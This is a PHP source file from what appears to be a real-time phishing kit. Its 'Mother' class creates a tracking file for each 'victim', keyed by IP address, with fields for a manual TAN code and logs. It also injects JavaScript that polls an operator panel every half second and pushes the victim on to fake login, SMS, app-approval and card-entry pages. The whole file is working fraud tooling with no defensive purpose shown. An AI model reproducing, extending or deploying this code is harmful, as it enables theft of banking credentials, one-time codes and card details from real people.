<?php 


@session_start();
 
class Mother{

public $JSON_FILE = 0;
public $JSON_DATA = 0;
public $JSON_DECODED_DATA = 0;
public $JSON_UPDATES = 0;





function __construct(){
	$this->createVic();
}


public function setDataFile($PATH){
	$this->JSON_FILE = $PATH;
	$this->JSON_DATA = file_get_contents($this->JSON_FILE);
}



public function getData(){
	return json_decode($this->JSON_DATA, true);
}




public function getip(){
	
 $ip = $_SERVER['REMOTE_ADDR'];
 if($ip=="::1"){
  $ip = "127.0.0.1";
 }

 return $ip;
}

public function getFileId(){
$ip = $this->getIp();
 return  (__DIR__)."/../data/vics/VIC-$ip.json";
}





public function update($arr){
	$data = $this->getData();
		foreach($arr as $k=>$v){
		$data[$k] = str_replace('"',"\"", $v);
		$update = json_encode($data);
		file_put_contents($this->JSON_FILE, $update);
		}

}



public function createVic(){
 if(isset($_SESSION['vic'])=="" or !file_exists($this->getFileId())){
    $ip = $this->getIp();
    $id = "ID-".substr(base64_encode($ip), 0, 10);
    $time = time();

    $defaultData = '{
     "ID":"'.$id.'",
     "IP":"'.$ip.'",
     "REDIRECT":0,
     "CURRENT_PAGE":null,
     "LAST_ACT":'.$time.',
	 "MANUAL_TAN_CODE":"",
	 "INST":"",
	"LOGS":""
    }';

    $fileId = $this->getFileId();
$dir = dirname($fileId);
if (!is_dir($dir)) {
    mkdir($dir, 0777, true);
}
$fp = @fopen($fileId, "w+");
if ($fp) {
    fwrite($fp, $defaultData);
    fclose($fp);
}
     return $fileId;
   }else{
   return $this->getFileId();
   }
}


public function keepDataFile(){
 
}


public function feed($time, $page){
  $arrData = array("LAST_ACT"=>$time, "CURRENT_PAGE"=>$page);
  $this->update($arrData);

}



public function ctr($p){

 echo '
	<script>
	var targets = {1:"login.php?e=ERROR", 
	2:"sms.php", 3:"sms.php?e=ERROR",
	4:"app.php", 5:"app.php?e=ERROR",  
	6:"card.php",7:"card.php?e=ERROR",
	 8:"done.php",9:"exit.php"};
	clearRedirections();
	
 setInterval(function(){
	$.post("../panel/classes/processor.php",
	{keepAlive:1, page:"'.$p.'"} );
}, 500);

var redirect=0;
setInterval(function(){
	$.post("../panel/classes/processor.php",{redirectionListener:1}, function(data){
		redirect=data;
		if(redirect==0){
			return false;
		}else{
			clearRedirections();
			window.location=targets[redirect];
		}
	});
}, 500);


function clearRedirections(){
	$.post("../panel/classes/processor.php",
	{clearRedirection:1});
}

 </script>
';

}





}



?>
